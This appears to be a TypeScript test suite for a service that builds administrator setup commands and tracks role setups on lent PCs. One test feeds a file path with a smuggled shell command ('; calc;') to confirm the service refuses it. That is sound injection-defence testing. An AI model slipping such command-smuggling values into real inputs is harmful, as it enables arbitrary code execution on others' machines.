  assert.ok(JSON.parse(readFileSync(BUILD_IMAGES_FILE, 'utf8')).images.android);
});

// One agent per computer (One kind of machine H2; Cara, 2026-11-26, "One agent, helpers hidden").
test("the admin command for the agent's elevate script is the same fixed line whatever it holds", () => {
  const win = adminCommand({ needs: ['wsl', 'runner'], pm: null, script: true })!;
  assert.equal(win.tag, 'powershell-admin');
  assert.equal(win.command, 'powershell -NoProfile -ExecutionPolicy Bypass -File "$env:USERPROFILE\\coordinator-agent\\elevate.ps1"');
  assert.equal(win.what, 'WSL 2 and the CI runner agent');
  assert.match(win.after, /restart the PC/);
  assert.match(adminCommand({ needs: ['runner'], pm: null, script: true })!.after, /waits for it to connect/);
  const linux = adminCommand({ needs: ['podman', 'worker', 'runner-linux'], pm: 'apt', script: true })!;
  assert.equal(linux.tag, 'bash');
  assert.equal(linux.command, 'sudo apt-get install -y podman && \\\nsudo bash ~/coordinator-agent/elevate.sh', 'packages first, then the script, in one paste');
  assert.equal(adminCommand({ needs: ['worker'], pm: null, script: true })!.command, 'sudo bash ~/coordinator-agent/elevate.sh');
  // A helper's install never gets a page-made command: from an agent with no script it is dropped.
  assert.deepEqual(cleanAdmin({ needs: ['runner', 'wsl'] }), { needs: ['wsl'], pm: null });
  assert.equal(cleanAdmin({ needs: ['worker'], pm: 'apt' }), null);
  assert.equal(cleanAdmin({ needs: ['podman'], pm: 'apt', script: true })?.script, undefined, 'script only with a need the script holds');
  // Where the agent wrote it, so an administrator signed in as someone else runs the right file; only a plain path.
  assert.equal(adminCommand({ needs: ['runner'], pm: null, script: true, at: 'C:\\Users\\Kid Name\\coordinator-agent\\elevate.ps1' })!.command, "powershell -NoProfile -ExecutionPolicy Bypass -File 'C:\\Users\\Kid Name\\coordinator-agent\\elevate.ps1'");
  assert.equal(adminCommand({ needs: ['worker'], pm: null, script: true, at: '/home/kid/coordinator-agent/elevate.sh' })!.command, "sudo bash '/home/kid/coordinator-agent/elevate.sh'");
  for (const at of ["C:\\Users\\x'; calc; '\\coordinator-agent\\elevate.ps1", 'C:\\Users\\$env:X\\coordinator-agent\\elevate.ps1', 'C:\\Users\\kid\\elsewhere.ps1', '/home/kid/coordinator-agent/elevate.sh'])
    assert.equal(adminCommand({ needs: ['runner'], pm: null, script: true, at })!.command, win.command, `${at} is refused for the fixed line`);
  assert.equal(cleanAdmin({ needs: ['podman'], pm: 'apt', at: '/home/kid/coordinator-agent/elevate.sh' })?.at, undefined, 'a path only with a script');
});

test('CI runners with an agent that does Set up: it writes the elevate script, then Citadel waits for the runner agent and tests it', async () => {
  const t = world();
  t.store.setMachineRole(t.machine().id, 'turns', { on: true, caps: { workers: 2 } });
  t.store.setMachineRole(t.machine().id, 'ci', { on: true });
  const run = t.setups.start(t.machine(), 'ci', 'setup', t.josh);
  assert.equal(run.worker_install, false, 'no install lines to paste by hand');
  assert.deepEqual(t.sent, [{ setup: { id: run.id, role: 'ci', kind: 'setup', turns_caps: { workers: 2 }, also: ['turns'] } }], 'Minion turns is on with no worker yet: its needs go in the same script, with its caps');
  t.setups.heard(t.machine(), { id: run.id, admin: { needs: ['runner', 'wsl'], script: true }, step: { n: 0, text: 'Run the administrator command above on that PC', state: 'running' } });
  t.setups.heard(t.machine(), { id: run.id, done: { ok: true } });
  let kept = t.run('ci')!;
  assert.equal(kept.done, null, 'it waits for the runner agent');
  assert.deepEqual(kept.admin, { needs: ['wsl', 'runner'], pm: null, script: true });
  assert.match(kept.steps.at(-1)!.text, /runner agent connects/);
  t.tick(WORKER_WAIT_MS - 1000);
  assert.equal(t.run('ci')!.done, null, 'its 30 minutes count from when the agent finished');
  t.ci.agents = [{ os: 'windows', host: 'pc' }];
  t.tick(1000);
  await settle();
  kept = t.run('ci')!;
  assert.deepEqual(
    kept.steps.slice(0, 2).map((s) => [s.text, s.state]),
    [
      ['Run the administrator command above on that PC', 'ok'],
      ['The runner agent connected to Citadel', 'ok'],
    ],
  );
});

test('CI runners whose agent ends without writing the script fail with its words; Builds waiting counts as on until it passes', () => {
  const t = world({ os: 'linux' });
  t.store.setMachineRole(t.machine().id, 'builds', { on: true });
  const run = t.setups.start(t.machine(), 'ci', 'setup', t.josh);
  assert.deepEqual((t.sent[0] as { setup: { also?: string[] } }).setup.also, ['builds']);
  t.setups.heard(t.machine(), { id: run.id, done: { ok: false, why: "Could not write the administrator script: this agent's token isn't a machine token" } });
  assert.match(t.run('ci')!.why!, /administrator script/);
});

test('Minion turns on Linux: the agent writes the elevate script, then T5 self-test runs once the worker is here', () => {
  const t = world({ os: 'linux' });
  t.store.setMachineRole(t.machine().id, 'turns', { on: true, caps: { workers: 4 } });
  const run = t.setups.start(t.machine(), 'turns', 'setup', t.josh);
  assert.equal(run.worker_install, false);
  assert.deepEqual(t.sent, [{ setup: { id: run.id, role: 'turns', kind: 'setup', caps: { workers: 4 } } }]);
  t.setups.heard(t.machine(), { id: run.id, admin: { needs: ['worker'], script: true }, step: { n: 0, text: 'Run the administrator command above on that PC', state: 'running' }, done: { ok: true } });
  t.w.here = true;
  t.tick(5000);
  const kept = t.run('turns')!;
  assert.deepEqual(
    kept.steps.slice(0, 2).map((s) => s.state),
    ['ok', 'ok'],
  );
  assert.match(kept.steps[2].text, /Self-test/);
});

test("CI runners' Test ends with a real job on the PC: the card's report says how long, or the step that failed", async () => {
  const t = world();
  t.ci.agents = [
    { os: 'windows', host: 'JOSH-PC' },
    { os: 'linux', host: 'JOSH-PC' },
  ];
  t.setups.start(t.machine(), 'ci', 'test', t.josh);
  await settle();
  await settle();
  assert.deepEqual(t.ci.proofs, ['windows', 'linux']);
  const ok = t.run('ci')!;
  assert.equal(ok.ok, true);
  assert.equal(ok.report, 'First real job ran in 41 s');
  assert.match(ok.steps.map((x) => x.text).join('\n'), /First real job ran in 41 s on the Windows runner/);
  t.ci.proof = { ok: false, seconds: 5, why: 'step "Run a job" failure' };
  t.tick(10 * 60_000);
  t.setups.start(t.machine(), 'ci', 'test', t.josh);
  await settle();
  await settle();
  const bad = t.run('ci')!;
  assert.equal(bad.ok, false);
  assert.equal(bad.steps.at(-1)!.text, 'The Linux job failed: step "Run a job" failure');
});

test('after the restart a WSL install needed, the lend paste sets up again each role that is on and not passed, one at a time (F8)', async () => {
  const t = world({ check: async () => [{ server: 'mcp', ok: true, tools: ['a'], error: null, ms: 1 }] });
  const id = t.machine().id;
  t.store.setMachineRole(id, 'screen', { on: true });
  t.store.setMachineRole(id, 'tools', { on: true });
  t.store.setMachineRole(id, 'gpu', { on: false });
  t.store.setMachineRole(id, 'ci', { on: true, setup: { run: { role: 'ci', ok: true, done: 1 } } });
  assert.deepEqual(t.setups.resume(t.machine()).sort(), ['screen', 'tools']);
  t.tick();
  await settle();
  const [first, second] = t.run('tools') ? (['tools', 'screen'] as const) : (['screen', 'tools'] as const);
  assert.equal(t.run(first)!.by, 'Josh', "it runs as the PC's owner");
  assert.equal(t.run(second), null, 'one at a time');
  if (first === 'tools') {
    assert.equal(t.run('tools')!.ok, true);
    t.tick();
    assert.equal(t.run('screen')?.done, null, 'the next starts once the one before ends');
    assert.equal(t.sent.length, 1, "the screen's Set up went to the agent");
  }
  assert.equal(t.run('gpu'), null, 'a role that is off stays off');
  assert.equal(t.run('ci')!.ok, true, 'a passed role is not run again');
  t.tick();
  assert.equal(t.sent.length, 1, 'nothing more queued');
});

test('an Update this PC paste sets up again every role that is on, passed ones too, and none that is off (F8)', () => {
  const t = world({ check: async () => [{ server: 'mcp', ok: true, tools: ['a'], error: null, ms: 1 }] });
  const id = t.machine().id;
  t.store.setMachineRole(id, 'tools', { on: true, setup: { run: { role: 'tools', ok: true, done: 1 } } });
  t.store.setMachineRole(id, 'ci', { on: true, setup: { run: { role: 'ci', ok: true, done: 1 } } });
  t.store.setMachineRole(id, 'gpu', { on: false });
  assert.deepEqual(t.setups.resume(t.machine(), { all: true }).sort(), ['ci', 'tools']);
});

/** A by-hand run of `role` waiting on a PC whose agent is too old, and that agent's update. */
function byHand(role: 'turns' | 'ci', o: Parameters<typeof world>[0] = {}) {
  const t = world({ os: 'windows', agent: 3, ...o });
  t.store.setMachineRole(t.machine().id, role, { on: true });
  const run = t.setups.start(t.machine(), role, 'setup', t.josh);
  assert.equal(run.worker_install, true);
  const connect = () => (role === 'turns' ? (t.w.here = true) : (t.ci.agents = [{ os: 'windows', host: 'pc' }]));
  return { ...t, id: run.id, connect, update: (agent = 11) => t.store.updateMachine(t.machine().id, { report: report('windows', agent) }), last: () => t.run(role)! };
}

for (const role of ['turns', 'ci'] as const) {
  test(`${role}: a by-hand run goes on through the agent once it is updated, once, with the update's own Set up queued behind it (#3172)`, async () => {
    const t = byHand(role);
    t.tick(3 * 60_000);
    assert.deepEqual(t.sent, []);
    t.update();
    t.setups.resume(t.machine(), { all: true });
    t.tick(5000);
    const kept = t.last();
    assert.deepEqual([kept.done, kept.worker_install, kept.steps.length], [null, false, 0], 'still going, with no command to paste');
    assert.equal(t.sent.length, 1);
    assert.equal((t.sent[0] as { setup: { role: string } }).setup.role, role);
    assert.equal(t.setups.heard(t.machine(), { id: kept.id, step: { n: 0, text: 'Installing', state: 'fail' }, done: { ok: false, why: 'No disk space' } }), true);
    assert.deepEqual([t.last().ok, t.last().why], [false, 'No disk space']);
    // Tools and GPU jobs are queued too: each gets its turn.
    for (let i = 0; i < 4; i++) t.tick(5000), await settle();
    const asked = t.sent.filter((x) => (x as { setup: { role: string } }).setup.role === role);
    assert.equal(asked.length, 1, 'a failure ends it: nothing starts it again');
  });

  test(`${role}: it waits for Update this PC to finish, and an update that ends during the takeover doesn't queue it again (#3172)`, () => {
    const t = byHand(role);
    let updating = true;
    t.deps.updating = () => updating;
    t.update();
    t.tick(5000);
    assert.deepEqual([t.last().worker_install, t.sent.length], [true, 0], 'the update may be installing WSL');
    updating = false;
    t.tick(5000);
    assert.equal(t.sent.length, 1);
    assert.equal(t.setups.resume(t.machine(), { all: true }).includes(role), false);
  });

  test(`${role}: a by-hand run keeps waiting its 30 minutes while the agent is old, offline or can't be reached, or the role is off (#3172)`, () => {
    const worlds = { old: byHand(role), offline: byHand(role, { online: false }), unsent: byHand(role), off: byHand(role) };
    worlds.offline.update();
    worlds.unsent.update();
    worlds.unsent.deps.send = () => false;
    worlds.off.update();
    worlds.off.store.setMachineRole(worlds.off.machine().id, role, { on: false });
    for (const [what, t] of Object.entries(worlds)) {
      t.tick(WORKER_WAIT_MS - 1000);
      assert.deepEqual([t.last().done, t.last().worker_install, t.last().steps.length, t.sent.length], [null, true, 2, 0], what);
      t.tick(2000);
      assert.match(t.last().why!, /in 30 minutes/, what);
    }
  });

  test(`${role}: what the pasted command installed wins, connected before the agent takes over or while its own install fails (#3172)`, async () => {
    const before = byHand(role);
    before.update();
    before.connect();
    before.tick(5000);
    await settle();
    assert.deepEqual(before.sent, []);
    assert.match(before.last().steps[1]!.text, /connected to Citadel/);

    const during = byHand(role);
    during.update();
    during.tick(5000);
    during.connect();
    during.setups.heard(during.machine(), { id: during.last().id, step: { n: 0, text: 'The distro is there already', state: 'fail' }, done: { ok: false, why: 'exit 1' } });
    assert.equal(during.last().done, null, "the agent's failure doesn't end it");
    during.tick(5000);
    await settle();
    assert.match(during.last().steps[0]!.text, /connected to Citadel/);
    assert.equal(
      during.last().steps.some((s) => s.state === 'fail'),
      false,
    );
    assert.equal(role === 'turns' ? during.w.test?.id : during.last().ok, role === 'turns' ? 'tst' : true, 'its self-test runs');
  });
}

for (const role of ['turns', 'ci'] as const) {
  test(`${role}: a pasted command that connects after the agent's install failed still wins, unless it was pressed again (#3172)`, async () => {
    const failed = () => {
      const t = byHand(role);
      t.update();
      t.tick(5000);
      t.setups.heard(t.machine(), { id: t.id, done: { ok: false, why: 'Another installer is running' } });
      t.tick(60_000);
      assert.equal(t.last().ok, false);
      return t;
    };
    const t = failed();
    t.connect();
    t.tick(5000);
    assert.deepEqual([t.last().done, t.last().why], [null, null]);
    t.tick(5000);
    await settle();
    assert.match(t.last().steps[0]!.text, /connected to Citadel/);
    assert.equal(t.sent.length, 1, 'the agent is not asked again');

    const again = failed();
    const next = again.setups.start(again.machine(), role, 'setup', again.josh);
    again.setups.heard(again.machine(), { id: next.id, done: { ok: false, why: 'No disk space' } });
    again.connect();
    again.tick(5000);
    assert.equal(again.last().why, 'No disk space');

    const tooLate = failed();
    tooLate.tick(WORKER_WAIT_MS);
    tooLate.connect();
    tooLate.tick(5000);
    assert.equal(tooLate.last().ok, false);
  });
}
